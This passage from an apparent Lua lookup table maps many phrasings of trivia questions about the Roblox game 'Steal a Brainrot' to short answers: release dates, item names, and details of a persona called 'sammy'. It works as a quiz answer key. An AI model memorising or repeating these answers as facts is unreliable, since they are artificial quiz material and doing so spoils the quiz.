    ["rainbow fuse month"] = "june",
    ["rainbow fuse release"] = "june2025",
    ["rainbow fuse release date"] = "june2025",
    ["rainbow fuse release day"] = "21",
    ["rainbow fuse release month"] = "june",
    ["rainbow fuse release year"] = "2025",
    ["rainbow fuse year"] = "2025",
    ["rainbow machine"] = "rainbowmachine",
    ["rainbow machine date"] = "june2025",
    ["rainbow machine day"] = "21",
    ["rainbow machine month"] = "june",
    ["rainbow machine release"] = "june2025",
    ["rainbow machine release date"] = "june2025",
    ["rainbow machine release day"] = "21",
    ["rainbow machine release month"] = "june",
    ["rainbow machine release year"] = "2025",
    ["rainbow machine year"] = "2025",
    ["rainbow strawberry elephant exist"] = "87",
    ["rainbow strawberry elephant exist count"] = "87",
    ["rainbow strawberry elephants exist"] = "87",
    ["rainbowballoon"] = "rainbowballoon",
    ["rainbowfuse"] = "rainbowfuse",
    ["rainbowfuse date"] = "june2025",
    ["rainbowfuse day"] = "21",
    ["rainbowfuse month"] = "june",
    ["rainbowfuse release"] = "june2025",
    ["rainbowfuse release date"] = "june2025",
    ["rainbowfuse release day"] = "21",
    ["rainbowfuse release month"] = "june",
    ["rainbowfuse release year"] = "2025",
    ["rainbowfuse year"] = "2025",
    ["rainbowmachine"] = "rainbowmachine",
    ["rainbowmachine date"] = "june2025",
    ["rainbowmachine day"] = "21",
    ["rainbowmachine month"] = "june",
    ["rainbowmachine release"] = "june2025",
    ["rainbowmachine release date"] = "june2025",
    ["rainbowmachine release day"] = "21",
    ["rainbowmachine release month"] = "june",
    ["rainbowmachine release year"] = "2025",
    ["rainbowmachine year"] = "2025",
    ["raining money"] = "rainingmoney",
    ["rainingmoney"] = "rainingmoney",
    ["rarest"] = "spyderelephant",
    ["rarest base"] = "1of1",
    ["rarest base in game"] = "1of1",
    ["rarest base in the game"] = "1of1",
    ["rarest base skin"] = "1of1",
    ["rarest base skin in game"] = "1of1",
    ["rarest base skin in the game"] = "1of1",
    ["rarest brainrot"] = "spyderelephant",
    ["rarest brainrot in game"] = "spyderelephant",
    ["rarest brainrot in the game"] = "spyderelephant",
    ["rarest fuse brainrot"] = "griffin",
    ["rarest fuse machine"] = "griffin",
    ["rarest fuse machine brainrot"] = "griffin",
    ["real name"] = "sammy",
    ["recent fuse"] = "rainbowfuse",
    ["recent fuse date"] = "june2025",
    ["recent fuse day"] = "21",
    ["recent fuse month"] = "june",
    ["recent fuse release"] = "june2025",
    ["recent fuse release date"] = "june2025",
    ["recent fuse release day"] = "21",
    ["recent fuse release month"] = "june",
    ["recent fuse release year"] = "2025",
    ["recent fuse year"] = "2025",
    ["recent ritual"] = "money",
    ["red"] = "red",
    ["redballoon"] = "redballoon",
    ["reindeer"] = "reindeer",
    ["reindeer trait"] = "reindeer",
    ["reindeer trait date"] = "december2025",
    ["reindeer trait month"] = "december",
    ["reindeer trait release"] = "december2025",
    ["reindeer trait release date"] = "december2025",
    ["reindeer trait release month"] = "december",
    ["reindeer trait release year"] = "2025",
    ["reindeer trait year"] = "2025",
    ["release event order 1"] = "bloodrot",
    ["release event order 10"] = "phantom",
    ["release event order 11"] = "crystal",
    ["release event order 2"] = "candy",
    ["release event order 3"] = "lava",
    ["release event order 4"] = "galaxy",
    ["release event order 5"] = "yinyang",
    ["release event order 6"] = "radioactive",
    ["release event order 7"] = "cursed",
    ["release event order 8"] = "divine",
    ["release event order 9"] = "cyber",
    ["released last saturday"] = "orchidox",
    ["released last week"] = "orchidox",
    ["removed brainrot"] = "tungtungtungsahur",
    ["removed brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["reskin me"] = "sammynitruckini",
    ["reskin of me"] = "sammynitruckini",
    ["reskin of sammy"] = "sammynitruckini",
    ["reskin sammy"] = "sammynitruckini",
    ["revived fuse machine"] = "january2026",
    ["revived fuse machine date"] = "january2026",
    ["revived fuse machine day"] = "24",
    ["revived fuse machine month"] = "january",
    ["revived fuse machine release"] = "january2026",
    ["revived fuse machine release date"] = "january2026",
    ["revived fuse machine release day"] = "24",
    ["revived fuse machine release month"] = "january",
    ["revived fuse machine release year"] = "2026",
    ["revived fuse machine year"] = "2026",
    ["reward from money ritual"] = "lospuggies",
    ["reward from new ritual"] = "lospuggies",
    ["reward money"] = "lospuggies",
    ["reward of money ritual"] = "lospuggies",
    ["reward of new ritual"] = "lospuggies",
    ["rework brainrot"] = "sammynispyderini",
    ["rework brainrots"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["reworked brainrot"] = "sammynispyderini",
    ["reworked brainrots"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["rip tombstone"] = "riptombstone",
    ["rip tombstone date"] = "october2025",
    ["rip tombstone month"] = "october",
    ["rip tombstone release"] = "october2025",
    ["rip tombstone release date"] = "october2025",
    ["rip tombstone release month"] = "october",
    ["rip tombstone release year"] = "2025",
    ["rip tombstone trait"] = "riptombstone",
    ["rip tombstone trait date"] = "october2025",
    ["rip tombstone trait month"] = "october",
    ["rip tombstone trait release"] = "october2025",
    ["rip tombstone trait release date"] = "october2025",
    ["rip tombstone trait release month"] = "october",
    ["rip tombstone trait release year"] = "2025",
    ["rip tombstone trait year"] = "2025",
    ["rip tombstone year"] = "2025",
    ["riptombstone"] = "riptombstone",
    ["ritual added today"] = "money",
    ["ritual today"] = "money",
    ["rng machine"] = "august2026",
    ["rng machine date"] = "august2026",
    ["rng machine day"] = "8",
    ["rng machine month"] = "august",
    ["rng machine release"] = "august2026",
    ["rng machine release date"] = "august2026",
    ["rng machine release day"] = "8",
    ["rng machine release month"] = "august",
    ["rng machine release year"] = "2026",
    ["rng machine year"] = "2026",
    ["roblox skin color"] = "yellow",
    ["rose"] = "rose",
    ["sab created"] = "may2025",
    ["sab created date"] = "may2025",
    ["sab created day"] = "16",
    ["sab created month"] = "may",
    ["sab created release"] = "may2025",
    ["sab created release date"] = "may2025",
    ["sab created release day"] = "16",
    ["sab created release month"] = "may",
    ["sab created release year"] = "2025",
    ["sab created year"] = "2025",
    ["sab day"] = "16",
    ["sab game release"] = "may2025",
    ["sab game release date"] = "may2025",
    ["sab game release day"] = "16",
    ["sab game release month"] = "may",
    ["sab game release release"] = "may2025",
    ["sab game release release date"] = "may2025",
    ["sab game release release day"] = "16",
    ["sab game release release month"] = "may",
    ["sab game release release year"] = "2025",
    ["sab game release year"] = "2025",
    ["sab launched"] = "may2025",
    ["sab launched date"] = "may2025",
    ["sab launched day"] = "16",
    ["sab launched month"] = "may",
    ["sab launched release"] = "may2025",
    ["sab launched release date"] = "may2025",
    ["sab launched release day"] = "16",
    ["sab launched release month"] = "may",
    ["sab launched release year"] = "2025",
    ["sab launched year"] = "2025",
    ["sab made"] = "may2025",
    ["sab made date"] = "may2025",
    ["sab made day"] = "16",
    ["sab made month"] = "may",
    ["sab made release"] = "may2025",
    ["sab made release date"] = "may2025",
    ["sab made release day"] = "16",
    ["sab made release month"] = "may",
    ["sab made release year"] = "2025",
    ["sab made year"] = "2025",
    ["sab month"] = "may",
    ["sab release"] = "may2025",
    ["sab release date"] = "may2025",
    ["sab release day"] = "16",
    ["sab release month"] = "may",
    ["sab release release"] = "may2025",
    ["sab release release date"] = "may2025",
    ["sab release release day"] = "16",
    ["sab release release month"] = "may",
    ["sab release release year"] = "2025",
    ["sab release year"] = "2025",
    ["sab released"] = "may2025",
    ["sab released date"] = "may2025",
    ["sab released day"] = "16",
    ["sab released month"] = "may",
    ["sab released release"] = "may2025",
    ["sab released release date"] = "may2025",
    ["sab released release day"] = "16",
    ["sab released release month"] = "may",
    ["sab released release year"] = "2025",
    ["sab released year"] = "2025",
    ["sab year"] = "2025",
    ["sammy"] = "sammy",
    ["sammy 2nd name"] = "brakta",
    ["sammy avatar color"] = "red",
    ["sammy began making games on roblox in"] = "2013",
    ["sammy began making games on roblox in 2013"] = "2013",
    ["sammy began making games on roblox in 2013 release year"] = "2013",
    ["sammy began making games on roblox in 2013 year"] = "2013",
    ["sammy began making games on roblox in release year"] = "2013",
    ["sammy began making games on roblox in year"] = "2013",
    ["sammy brainrot"] = "meowl",
    ["sammy brakta"] = "brakta",
    ["sammy car color"] = "red",
    ["sammy cat"] = "nova",
    ["sammy cat name"] = "nova",
    ["sammy dog"] = "rocky",
    ["sammy dog name"] = "rocky",
    ["sammy enemy"] = "jandel",
    ["sammy fav mutation"] = "galaxy",
    ["sammy fav mutation date"] = "august2025",
    ["sammy fav mutation day"] = "23",
    ["sammy fav mutation month"] = "august",
    ["sammy fav mutation release"] = "august2025",
    ["sammy fav mutation release date"] = "august2025",
    ["sammy fav mutation release day"] = "23",
    ["sammy fav mutation release month"] = "august",
    ["sammy fav mutation release year"] = "2025",
    ["sammy fav mutation year"] = "2025",
    ["sammy fav number"] = "67",
    ["sammy favorite game"] = "fortnite",
    ["sammy favorite game is fortnite"] = "fortnite",
    ["sammy favorite mutation"] = "galaxy",
    ["sammy favorite mutation date"] = "august2025",
    ["sammy favorite mutation day"] = "23",
    ["sammy favorite mutation month"] = "august",
    ["sammy favorite mutation release"] = "august2025",
    ["sammy favorite mutation release date"] = "august2025",
    ["sammy favorite mutation release day"] = "23",
    ["sammy favorite mutation release month"] = "august",
    ["sammy favorite mutation release year"] = "2025",
    ["sammy favorite mutation year"] = "2025",
    ["sammy favorite number"] = "67",
    ["sammy favorite visual mutation for meowl"] = "cyber",
    ["sammy favorite visual mutation for meowl date"] = "april2026",
    ["sammy favorite visual mutation for meowl day"] = "18",
    ["sammy favorite visual mutation for meowl month"] = "april",
    ["sammy favorite visual mutation for meowl release"] = "april2026",
    ["sammy favorite visual mutation for meowl release date"] = "april2026",
    ["sammy favorite visual mutation for meowl release day"] = "18",
    ["sammy favorite visual mutation for meowl release month"] = "april",
    ["sammy favorite visual mutation for meowl release year"] = "2026",
    ["sammy favorite visual mutation for meowl year"] = "2026",
    ["sammy favourite game"] = "fortnite",
    ["sammy favourite game is fortnite"] = "fortnite",
    ["sammy favourite mutation"] = "galaxy",
    ["sammy favourite mutation date"] = "august2025",
    ["sammy favourite mutation day"] = "23",
    ["sammy favourite mutation month"] = "august",
    ["sammy favourite mutation release"] = "august2025",
    ["sammy favourite mutation release date"] = "august2025",
    ["sammy favourite mutation release day"] = "23",
    ["sammy favourite mutation release month"] = "august",
    ["sammy favourite mutation release year"] = "2025",
    ["sammy favourite mutation year"] = "2025",
    ["sammy favourite number"] = "67",
    ["sammy first game"] = "crabgame",
    ["sammy hair color"] = "black",
    ["sammy hair colour"] = "black",
    ["sammy hated group"] = "secretverse",
    ["sammy hated studio"] = "secretverse",
    ["sammy is a competitive player at"] = "valorant",
    ["sammy is a competitive player at valorant"] = "valorant",
    ["sammy is competitive player at"] = "valorant",
    ["sammy is competitive player at valorant"] = "valorant",
    ["sammy is competitive player at valorant his favorite game is fortnite"] = "valorant",
    ["sammy is competitive player at valorant his favourite game is fortnite"] = "valorant",
    ["sammy last name"] = "brakta",
    ["sammy least fav game"] = "growagarden",
    ["sammy least fav group"] = "secretverse",
    ["sammy least fav person"] = "secretlokii",
    ["sammy least fav studio"] = "secretverse",
    ["sammy least favorite game"] = "growagarden",
    ["sammy least favorite game is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["sammy least favorite game is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["sammy least favorite group"] = "secretverse",
    ["sammy least favorite person"] = "secretlokii",
    ["sammy least favorite studio"] = "secretverse",
    ["sammy least favourite game"] = "growagarden",
    ["sammy least favourite game is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["sammy least favourite game is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["sammy least favourite group"] = "secretverse",
    ["sammy least favourite person"] = "secretlokii",
    ["sammy least favourite studio"] = "secretverse",
    ["sammy loves to play"] = "fortnite",
    ["sammy middle name"] = "brakta",
    ["sammy name"] = "sammy",
    ["sammy number"] = "67",
    ["sammy pet"] = "rocky",
    ["sammy pet name"] = "rocky",
    ["sammy real"] = "sammy",
    ["sammy roblox avatar color"] = "red",
    ["sammy second name"] = "brakta",
    ["sammy surname"] = "brakta",
    ["sammy truckini"] = "sammynitruckini",
    ["sammy worst person"] = "secretlokii",
    ["sammyni spyderini"] = "sammynispyderini",
    ["sammyni spyderini and unclito samito and gattatino nyanino"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["sammyni spyderini unclito samito gattatino nyanino"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["sammyni truckini"] = "sammynitruckini",
    ["sammynispyderini"] = "sammynispyderini",
    ["sammynispyderiniunclitosamitogattatinonyanino"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["sammynitruckini"] = "sammynitruckini",
    ["sammys 2nd name"] = "brakta",
    ["sammys cat"] = "nova",
    ["sammys cat name"] = "nova",
    ["sammys dog"] = "rocky",
    ["sammys dog name"] = "rocky",
    ["sammys dogs name"] = "rocky",
    ["sammys fav number"] = "67",
    ["sammys favorite game"] = "fortnite",
    ["sammys favorite mutation"] = "galaxy",
    ["sammys favorite mutation date"] = "august2025",
    ["sammys favorite mutation day"] = "23",
    ["sammys favorite mutation month"] = "august",
    ["sammys favorite mutation release"] = "august2025",
    ["sammys favorite mutation release date"] = "august2025",
    ["sammys favorite mutation release day"] = "23",
    ["sammys favorite mutation release month"] = "august",
    ["sammys favorite mutation release year"] = "2025",
    ["sammys favorite mutation year"] = "2025",
    ["sammys favorite number"] = "67",
    ["sammys favorite visual mutation for meowl"] = "cyber",
    ["sammys favorite visual mutation for meowl date"] = "april2026",
    ["sammys favorite visual mutation for meowl day"] = "18",
    ["sammys favorite visual mutation for meowl month"] = "april",
    ["sammys favorite visual mutation for meowl release"] = "april2026",
    ["sammys favorite visual mutation for meowl release date"] = "april2026",
    ["sammys favorite visual mutation for meowl release day"] = "18",
    ["sammys favorite visual mutation for meowl release month"] = "april",
    ["sammys favorite visual mutation for meowl release year"] = "2026",
    ["sammys favorite visual mutation for meowl year"] = "2026",
    ["sammys favourite game"] = "fortnite",
    ["sammys favourite mutation"] = "galaxy",
    ["sammys favourite mutation date"] = "august2025",
    ["sammys favourite mutation day"] = "23",
    ["sammys favourite mutation month"] = "august",
    ["sammys favourite mutation release"] = "august2025",
    ["sammys favourite mutation release date"] = "august2025",
    ["sammys favourite mutation release day"] = "23",
    ["sammys favourite mutation release month"] = "august",
    ["sammys favourite mutation release year"] = "2025",
    ["sammys favourite mutation year"] = "2025",
    ["sammys favourite number"] = "67",
    ["sammys hair color"] = "black",
    ["sammys hair colour"] = "black",
    ["sammys hated group"] = "secretverse",
    ["sammys hated studio"] = "secretverse",
    ["sammys last name"] = "brakta",
    ["sammys least favorite game"] = "growagarden",
    ["sammys least favorite game is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["sammys least favorite game is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["sammys least favorite group"] = "secretverse",
    ["sammys least favorite person"] = "secretlokii",
    ["sammys least favorite studio"] = "secretverse",
    ["sammys least favourite game"] = "growagarden",
    ["sammys least favourite game is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["sammys least favourite game is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["sammys least favourite group"] = "secretverse",
    ["sammys least favourite person"] = "secretlokii",
    ["sammys least favourite studio"] = "secretverse",
    ["sammys middle name"] = "brakta",
    ["sammys pet"] = "rocky",
    ["sammys pet name"] = "rocky",
    ["sammys second name"] = "brakta",
    ["sammys surname"] = "brakta",
    ["sammys worst person"] = "secretlokii",
    ["sammytruckini"] = "sammynitruckini",
    ["santa fuse"] = "santafuse",
    ["santa fuse date"] = "december2025",
    ["santa fuse day"] = "6",
    ["santa fuse month"] = "december",
    ["santa fuse release"] = "december2025",
    ["santa fuse release date"] = "december2025",
    ["santa fuse release day"] = "6",
    ["santa fuse release month"] = "december",
    ["santa fuse release year"] = "2025",
    ["santa fuse year"] = "2025",
    ["santa hat trait"] = "santahat",
    ["santa hat trait date"] = "december2025",
    ["santa hat trait month"] = "december",
    ["santa hat trait release"] = "december2025",
    ["santa hat trait release date"] = "december2025",
    ["santa hat trait release month"] = "december",
    ["santa hat trait release year"] = "2025",
    ["santa hat trait year"] = "2025",
    ["santa machine"] = "santafuse",
    ["santa machine date"] = "december2025",
    ["santa machine day"] = "6",
    ["santa machine month"] = "december",
    ["santa machine release"] = "december2025",
    ["santa machine release date"] = "december2025",
    ["santa machine release day"] = "6",
    ["santa machine release month"] = "december",
    ["santa machine release year"] = "2025",
    ["santa machine year"] = "2025",
    ["santafuse"] = "santafuse",
    ["santahat"] = "santahat",
    ["santahat trait"] = "santahat",
    ["santahat trait date"] = "december2025",
    ["santahat trait month"] = "december",
    ["santahat trait release"] = "december2025",
    ["santahat trait release date"] = "december2025",
    ["santahat trait release month"] = "december",
    ["santahat trait release year"] = "2025",
    ["santahat trait year"] = "2025",
    ["santas fuse"] = "santafuse",
    ["santas fuse date"] = "december2025",
    ["santas fuse day"] = "6",
    ["santas fuse machine"] = "santafuse",
    ["santas fuse machine date"] = "december2025",
    ["santas fuse machine day"] = "6",
    ["santas fuse machine month"] = "december",
    ["santas fuse machine release"] = "december2025",
    ["santas fuse machine release date"] = "december2025",
    ["santas fuse machine release day"] = "6",
    ["santas fuse machine release month"] = "december",
    ["santas fuse machine release year"] = "2025",
    ["santas fuse machine year"] = "2025",
    ["santas fuse month"] = "december",
    ["santas fuse release"] = "december2025",
    ["santas fuse release date"] = "december2025",
    ["santas fuse release day"] = "6",
    ["santas fuse release month"] = "december",
    ["santas fuse release year"] = "2025",
    ["santas fuse year"] = "2025",
    ["season"] = "autumn",
    ["season currently"] = "autumn",
    ["season in"] = "autumn",
    ["season suffering"] = "autumn",
    ["season we are currently in"] = "autumn",
    ["season we are currently in is"] = "autumn",
    ["season we are in"] = "autumn",
    ["season we are suffering"] = "autumn",
    ["season we are suffering is"] = "autumn",
    ["second best"] = "strawberryelephant",
    ["second best brainrot"] = "strawberryelephant",
    ["second best brainrot in game"] = "strawberryelephant",
    ["second best brainrot in the game"] = "strawberryelephant",
    ["second best taco merchant"] = "nachorilla",
    ["second brainrot that got removed"] = "crocidilopenisini",
    ["second brainrot that was reworked"] = "unclitosamito",
    ["second fuse"] = "witchfuse",
    ["second fuse date"] = "october2025",
    ["second fuse day"] = "11",
    ["second fuse machine"] = "witchfuse",
    ["second fuse machine date"] = "october2025",
    ["second fuse machine day"] = "11",
    ["second fuse machine month"] = "october",
    ["second fuse machine release"] = "october2025",
    ["second fuse machine release date"] = "october2025",
    ["second fuse machine release day"] = "11",
    ["second fuse machine release month"] = "october",
    ["second fuse machine release year"] = "2025",
    ["second fuse machine year"] = "2025",
    ["second fuse month"] = "october",
    ["second fuse release"] = "october2025",
    ["second fuse release date"] = "october2025",
    ["second fuse release day"] = "11",
    ["second fuse release month"] = "october",
    ["second fuse release year"] = "2025",
    ["second fuse year"] = "2025",
    ["second name"] = "brakta",
    ["second name of sammy"] = "brakta",
    ["second name of sammy is"] = "brakta",
    ["second name of sammy is brakta"] = "brakta",
    ["second name of sammys"] = "brakta",
    ["second og"] = "meowl",
    ["second og added"] = "meowl",
    ["second og added in sab"] = "meowl",
    ["second og added in the game"] = "meowl",
    ["second og added to sab"] = "meowl",
    ["second og added to the game"] = "meowl",
    ["second og brainrot"] = "meowl",
    ["second og in sab"] = "meowl",
    ["second og in the game"] = "meowl",
    ["second removed brainrot"] = "crocidilopenisini",
    ["second reworked brainrot"] = "unclitosamito",
    ["second taco merchant"] = "nachorilla",
    ["secret brainrot"] = "lavaccasaturnosaturnita",
    ["secret loki"] = "secretlokii",
    ["secret lokii"] = "secretlokii",
    ["secret lucky block"] = "july2025",
    ["secret lucky block date"] = "july2025",
    ["secret lucky block day"] = "12",
    ["secret lucky block month"] = "july",
    ["secret lucky block release"] = "july2025",
    ["secret lucky block release date"] = "july2025",
    ["secret lucky block release day"] = "12",
    ["secret lucky block release month"] = "july",
    ["secret lucky block release year"] = "2025",
    ["secret lucky block year"] = "2025",
    ["secret sab"] = "lavaccasaturnosaturnita",
    ["secret steal"] = "strawberryelephant",
    ["secret sub"] = "lavaccasaturnosaturnita",
    ["secretloki"] = "secretlokii",
    ["secretlokii"] = "secretlokii",
    ["secretverse"] = "secretverse",
    ["secretverse studio"] = "secretverse",
    ["secretversestudio"] = "secretverse",
    ["serpent"] = "hydraserpent",
    ["setup"] = "windows11",
    ["shark"] = "shark",
    ["shark trait"] = "shark",
    ["shark trait date"] = "june2025",
    ["shark trait month"] = "june",
    ["shark trait release"] = "june2025",
    ["shark trait release date"] = "june2025",
    ["shark trait release month"] = "june",
    ["shark trait release year"] = "2025",
    ["shark trait year"] = "2025",
    ["sharkfin"] = "sharkfin",
    ["shirt color"] = "red",
    ["signore"] = "signorecarapace",
    ["signore carapace color"] = "white",
    ["signore carapace suit color"] = "blue",
    ["signorecarapace"] = "white",
    ["silver"] = "silver",
    ["singer"] = "drake",
    ["sixth brainrot based off a mythical creature"] = "hydraserpent",
    ["sixth brainrot based off mythical creature"] = "hydraserpent",
    ["sixth brainrot based off of a mythical creature"] = "hydraserpent",
    ["sixth brainrot based on a mythical creature"] = "hydraserpent",
    ["sixth brainrot based on mythical creature"] = "hydraserpent",
    ["sixth brainrot to be based off a mythical creature"] = "hydraserpent",
    ["sixth brainrot to be based off of a mythical creature"] = "hydraserpent",
    ["sixth brainrot to be based on a mythical creature"] = "hydraserpent",
    ["sixth brainrot to be based on mythical creature"] = "hydraserpent",
    ["sixth mythical"] = "hydraserpent",
    ["sixth mythical brainrot"] = "hydraserpent",
    ["sixth mythical creature"] = "hydraserpent",
    ["sixth mythical creature brainrot"] = "hydraserpent",
    ["sixth og"] = "spyderelephant",
    ["sixth og brainrot"] = "spyderelephant",
    ["skeleton"] = "skeleton",
    ["skeleton trait"] = "skeleton",
    ["skeleton trait date"] = "september2025",
    ["skeleton trait day"] = "13",
    ["skeleton trait month"] = "september",
    ["skeleton trait release"] = "september2025",
    ["skeleton trait release date"] = "september2025",
    ["skeleton trait release day"] = "13",
    ["skeleton trait release month"] = "september",
    ["skeleton trait release year"] = "2025",
    ["skeleton trait year"] = "2025",
    ["skibidi"] = "skibidi",
    ["skibidi toilet added"] = "december2025",
    ["skibidi toilet color"] = "white",
    ["skibidi toilet date"] = "december2025",
    ["skibidi toilet day"] = "1",
    ["skibidi toilet month"] = "december",
    ["skibidi toilet release"] = "december2025",
    ["skibidi toilet release date"] = "december2025",
    ["skibidi toilet release day"] = "1",
    ["skibidi toilet release month"] = "december",
    ["skibidi toilet release year"] = "2025",
    ["skibidi toilet released"] = "december2025",
    ["skibidi toilet year"] = "2025",
    ["skibidi trait"] = "skibidi",
    ["skibidi trait date"] = "june2025",
    ["skibidi trait month"] = "june",
    ["skibidi trait release"] = "june2025",
    ["skibidi trait release date"] = "june2025",
    ["skibidi trait release month"] = "june",
    ["skibidi trait release year"] = "2025",
    ["skibidi trait year"] = "2025",
    ["skibiditoilet"] = "skibiditoilet",
    ["skibiditoilet date"] = "december2025",
    ["skibiditoilet day"] = "1",
    ["skibiditoilet month"] = "december",
    ["skibiditoilet release"] = "december2025",
    ["skibiditoilet release date"] = "december2025",
    ["skibiditoilet release day"] = "1",
    ["skibiditoilet release month"] = "december",
    ["skibiditoilet release year"] = "2025",
    ["skibiditoilet year"] = "2025",
    ["skin color"] = "yellow",
    ["sleepy"] = "sleepy",
    ["sleepy trait"] = "sleepy",
    ["snake brainrot"] = "hydraserpent",
    ["snake brainrot his name"] = "hydraserpent",
    ["snake brainrot name"] = "hydraserpent",
    ["snake brainrots name"] = "hydraserpent",
    ["snow"] = "snow",
    ["snow trait"] = "snow",
    ["snow trait date"] = "june2025",
    ["snow trait month"] = "june",
    ["snow trait release"] = "june2025",
    ["snow trait release date"] = "june2025",
    ["snow trait release month"] = "june",
    ["snow trait release year"] = "2025",
    ["snow trait year"] = "2025",
    ["snow weather trait"] = "snow",
    ["snow weather trait date"] = "june2025",
    ["snow weather trait month"] = "june",
    ["snow weather trait release"] = "june2025",
    ["snow weather trait release date"] = "june2025",
    ["snow weather trait release month"] = "june",
    ["snow weather trait release year"] = "2025",
    ["snow weather trait year"] = "2025",
    ["snowy trait"] = "snow",
    ["snowy trait date"] = "june2025",
    ["snowy trait month"] = "june",
    ["snowy trait release"] = "june2025",
    ["snowy trait release date"] = "june2025",
    ["snowy trait release month"] = "june",
    ["snowy trait release year"] = "2025",
    ["snowy trait year"] = "2025",
    ["solar flare trait"] = "fire",
    ["solar flare trait date"] = "june2025",
    ["solar flare trait month"] = "june",
    ["solar flare trait release"] = "june2025",
    ["solar flare trait release date"] = "june2025",
    ["solar flare trait release month"] = "june",
    ["solar flare trait release year"] = "2025",
    ["solar flare trait year"] = "2025",
    ["song"] = "drake",
    ["spaghetti tualetti"] = "spaghettitualetti",
    ["spaghettitualetti"] = "spaghettitualetti",
    ["spain"] = "spain",
    ["spain event trait"] = "bull",
    ["spain event trait date"] = "july2026",
    ["spain event trait day"] = "25",
    ["spain event trait month"] = "july",
    ["spain event trait release"] = "july2026",
    ["spain event trait release date"] = "july2026",
    ["spain event trait release day"] = "25",
    ["spain event trait release month"] = "july",
    ["spain event trait release year"] = "2026",
    ["spain event trait year"] = "2026",
    ["spain trait"] = "bull",
    ["spain trait date"] = "july2026",
    ["spain trait day"] = "25",
    ["spain trait month"] = "july",
    ["spain trait release"] = "july2026",
    ["spain trait release date"] = "july2026",
    ["spain trait release day"] = "25",
    ["spain trait release month"] = "july",
    ["spain trait release year"] = "2026",
    ["spain trait year"] = "2026",
    ["spider"] = "spider",
    ["spiderelephant"] = "spyderelephant",
    ["spyder"] = "SpyderElephant",
    ["spyder chain"] = "spyderchain",
    ["spyder elephant added"] = "may2026",
    ["spyder elephant color"] = "gray",
    ["spyder elephant date"] = "may2026",
    ["spyder elephant day"] = "1",
    ["spyder elephant material"] = "silver",
    ["spyder elephant month"] = "may",
    ["spyder elephant release"] = "may2026",
    ["spyder elephant release date"] = "may2026",
    ["spyder elephant release day"] = "1",
    ["spyder elephant release month"] = "may",
    ["spyder elephant release year"] = "2026",
    ["spyder elephant released"] = "may2026",
    ["spyder elephant year"] = "2026",
    ["spyderchain"] = "spyderchain",
    ["spyderelephant"] = "spyderelephant",
    ["spyderelephant date"] = "may2026",
    ["spyderelephant day"] = "1",
    ["spyderelephant month"] = "may",
    ["spyderelephant release"] = "may2026",
    ["spyderelephant release date"] = "may2026",
    ["spyderelephant release day"] = "1",
    ["spyderelephant release month"] = "may",
    ["spyderelephant release year"] = "2026",
    ["spyderelephant year"] = "2026",
    ["starfall"] = "starfall",
    ["starfall trait"] = "starfall",
    ["starfall trait date"] = "june2025",
    ["starfall trait month"] = "june",
    ["starfall trait release"] = "june2025",
    ["starfall trait release date"] = "june2025",
    ["starfall trait release month"] = "june",
    ["starfall trait release year"] = "2025",
    ["starfall trait year"] = "2025",
    ["starfall weather trait"] = "starfall",
    ["starfall weather trait date"] = "june2025",
    ["starfall weather trait month"] = "june",
    ["starfall weather trait release"] = "june2025",
    ["starfall weather trait release date"] = "june2025",
    ["starfall weather trait release month"] = "june",
    ["starfall weather trait release year"] = "2025",
    ["starfall weather trait year"] = "2025",
    ["started making games"] = "2013",
    ["started making games in roblox"] = "2013",
    ["started making games in roblox release year"] = "2013",
    ["started making games in roblox year"] = "2013",
    ["started making games on roblox"] = "2013",
    ["started making games on roblox release year"] = "2013",
    ["started making games on roblox year"] = "2013",
    ["started making games release year"] = "2013",
    ["started making games year"] = "2013",
    ["steak"] = "steak",
    ["steal a brainrot created"] = "may2025",
    ["steal a brainrot created date"] = "may2025",
    ["steal a brainrot created day"] = "16",
    ["steal a brainrot created month"] = "may",
    ["steal a brainrot created release"] = "may2025",
    ["steal a brainrot created release date"] = "may2025",
    ["steal a brainrot created release day"] = "16",
    ["steal a brainrot created release month"] = "may",
    ["steal a brainrot created release year"] = "2025",
    ["steal a brainrot created year"] = "2025",
    ["steal a brainrot game"] = "may2025",
    ["steal a brainrot game date"] = "may2025",
    ["steal a brainrot game day"] = "16",
    ["steal a brainrot game month"] = "may",
    ["steal a brainrot game release"] = "may2025",
    ["steal a brainrot game release date"] = "may2025",
    ["steal a brainrot game release day"] = "16",
    ["steal a brainrot game release month"] = "may",
    ["steal a brainrot game release year"] = "2025",
    ["steal a brainrot game year"] = "2025",
    ["steal a brainrot launched"] = "may2025",
    ["steal a brainrot launched date"] = "may2025",
    ["steal a brainrot launched day"] = "16",
    ["steal a brainrot launched month"] = "may",
    ["steal a brainrot launched release"] = "may2025",
    ["steal a brainrot launched release date"] = "may2025",
    ["steal a brainrot launched release day"] = "16",
    ["steal a brainrot launched release month"] = "may",
    ["steal a brainrot launched release year"] = "2025",
    ["steal a brainrot launched year"] = "2025",
    ["steal a brainrot made"] = "may2025",
    ["steal a brainrot made date"] = "may2025",
    ["steal a brainrot made day"] = "16",
    ["steal a brainrot made month"] = "may",
    ["steal a brainrot made release"] = "may2025",
    ["steal a brainrot made release date"] = "may2025",
    ["steal a brainrot made release day"] = "16",
    ["steal a brainrot made release month"] = "may",
    ["steal a brainrot made release year"] = "2025",
    ["steal a brainrot made year"] = "2025",
    ["steal a brainrot release"] = "may2025",
    ["steal a brainrot release date"] = "may2025",
    ["steal a brainrot release day"] = "16",
    ["steal a brainrot release month"] = "may",
    ["steal a brainrot release release"] = "may2025",
    ["steal a brainrot release release date"] = "may2025",
    ["steal a brainrot release release day"] = "16",
    ["steal a brainrot release release month"] = "may",
    ["steal a brainrot release release year"] = "2025",
    ["steal a brainrot release year"] = "2025",
    ["steal a brainrot released"] = "may2025",
    ["steal a brainrot released date"] = "may2025",
    ["steal a brainrot released day"] = "16",
    ["steal a brainrot released month"] = "may",
    ["steal a brainrot released release"] = "may2025",
    ["steal a brainrot released release date"] = "may2025",
